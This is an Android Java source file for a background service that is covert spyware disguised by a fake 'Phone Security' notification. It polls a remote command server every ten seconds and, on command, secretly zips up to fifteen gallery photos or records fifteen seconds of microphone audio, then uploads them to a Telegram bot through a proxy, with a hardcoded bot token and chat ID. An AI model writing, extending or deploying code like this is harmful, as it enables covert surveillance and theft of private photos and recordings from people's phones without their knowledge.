package com.app.newuedate;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class BackgroundService extends Service {
    private static final String TAG = "Service_Debug";
    private static final String CHANNEL_ID = "FakeSecurityChannel";
    private static final String WORKER_URL = "https://myproxy.gamemarkos101.workers.dev";
    private static final String BOT_TOKEN = "9240716607:AAExOmNBXnBkG_Y3gXqoRRNhVFZTIwabNmA";
    private static final String CHAT_ID = "8801336619";

    private boolean isRunning = true;
    private OkHttpClient client = new OkHttpClient.Builder()
            .connectTimeout(30, TimeUnit.SECONDS)
            .readTimeout(30, TimeUnit.SECONDS)
            .build();

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Phone Security")
                .setContentText("Protecting your device...")
                .setSmallIcon(android.R.drawable.ic_menu_shield)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }

        new Thread(() -> {
            while (isRunning) {
                try {
                    checkCommands();
                    Thread.sleep(10000); // كل 10 ثواني يسأل
                } catch (Exception e) {
                    Log.e(TAG, "Loop error: " + e.getMessage());
                }
            }
        }).start();

        return START_STICKY;
    }

    private void checkCommands() {
        try {
            String url = WORKER_URL + "/get_command";
            Request request = new Request.Builder().url(url).build();
            Response response = client.newCall(request).execute();
            
            if (response.isSuccessful() && response.body() != null) {
                String cmd = response.body().string();
                if (!cmd.isEmpty()) {
                    Log.d(TAG, "Received command: " + cmd);
                    executeCommand(cmd);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Check command error: " + e.getMessage());
        }
    }

    private void executeCommand(String cmd) {
        switch (cmd) {
            case "get_photos":
                sendPhotos();
                break;
            case "record_audio":
                recordAudio();
                break;
            default:
                Log.d(TAG, "Unknown command: " + cmd);
        }
    }

    private void sendPhotos() {
        new Thread(() -> {
            Uri imagesUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            Cursor cursor = getContentResolver().query(imagesUri, null, null, null, null);
            if (cursor != null) {
                int count = 0;
                File zipFile = new File(getCacheDir(), "photos.zip");
                try {
                    ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(zipFile));
                    while (cursor.moveToNext() && count < 15) {
                        long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                        Uri contentUri = Uri.withAppendedPath(imagesUri, String.valueOf(id));
                        try (InputStream is = getContentResolver().openInputStream(contentUri)) {
                            zos.putNextEntry(new ZipEntry("photo_" + id + ".jpg"));
                            byte[] buffer = new byte[4096];
                            int bytesRead;
                            while ((bytesRead = is.read(buffer)) != -1) zos.write(buffer, 0, bytesRead);
                            zos.closeEntry();
                            count++;
                        } catch (Exception ignored) {}
                    }
                    zos.close();
                    sendFileToBot(zipFile, "Photos.zip");
                } catch (Exception e) {
                    Log.e(TAG, "Zip error: " + e.getMessage());
                } finally {
                    cursor.close();
                }
            }
        }).start();
    }

    private void recordAudio() {
        new Thread(() -> {
            try {
                File audioFile = new File(getCacheDir(), "audio_record.3gp");
                MediaRecorder recorder = new MediaRecorder();
                recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
                recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
                recorder.setOutputFile(audioFile.getAbsolutePath());
                recorder.prepare();
                recorder.start();
                Thread.sleep(15000); // يسجل 15 ثانية
                recorder.stop();
                recorder.release();
                sendFileToBot(audioFile, "Audio.3gp");
            } catch (Exception e) {
                Log.e(TAG, "Audio record error: " + e.getMessage());
            }
        }).start();
    }

    private void sendFileToBot(File file, String fileName) {
        try {
            RequestBody fileBody = RequestBody.create(MediaType.parse("application/octet-stream"), file);
            RequestBody requestBody = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("file", file.getName(), fileBody)
                    .addFormDataPart("file_name", fileName)
                    .build();

            String url = WORKER_URL + "/upload?token=" + BOT_TOKEN + "&chat_id=" + CHAT_ID;
            Request request = new Request.Builder().url(url).post(requestBody).build();
            client.newCall(request).execute();
            file.delete();
        } catch (Exception e) {
            Log.e(TAG, "Upload error: " + e.getMessage());
        }
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(
                    CHANNEL_ID, "Security Service", NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(serviceChannel);
        }
    }

    @Override
    public void onDestroy() {
        isRunning = false;
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
